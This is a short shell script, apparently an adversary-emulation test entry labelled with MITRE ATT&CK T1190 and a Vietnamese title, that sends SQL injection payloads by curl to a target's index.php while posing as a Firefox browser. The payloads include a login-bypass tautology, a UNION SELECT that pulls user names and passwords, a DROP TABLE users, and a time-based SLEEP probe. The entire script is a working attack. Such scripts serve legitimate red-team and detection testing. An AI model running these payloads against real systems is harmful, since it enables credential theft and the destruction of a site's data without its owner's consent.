# id: T1190-sqli
# attack: T1190
# tactic: initial-access
# name: SQL injection qua tham số URL (UA trình duyệt, không dùng tool)
# executor: attacker
UA="Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0"
for p in "id=1%27%20OR%20%271%27=%271" "id=1%20UNION%20SELECT%20user,password%20FROM%20users" "id=1;DROP%20TABLE%20users--" "q=1%27%20AND%20SLEEP(5)--"; do
  curl -s -o /dev/null -A "$UA" "http://$TARGET/index.php?$p"
done
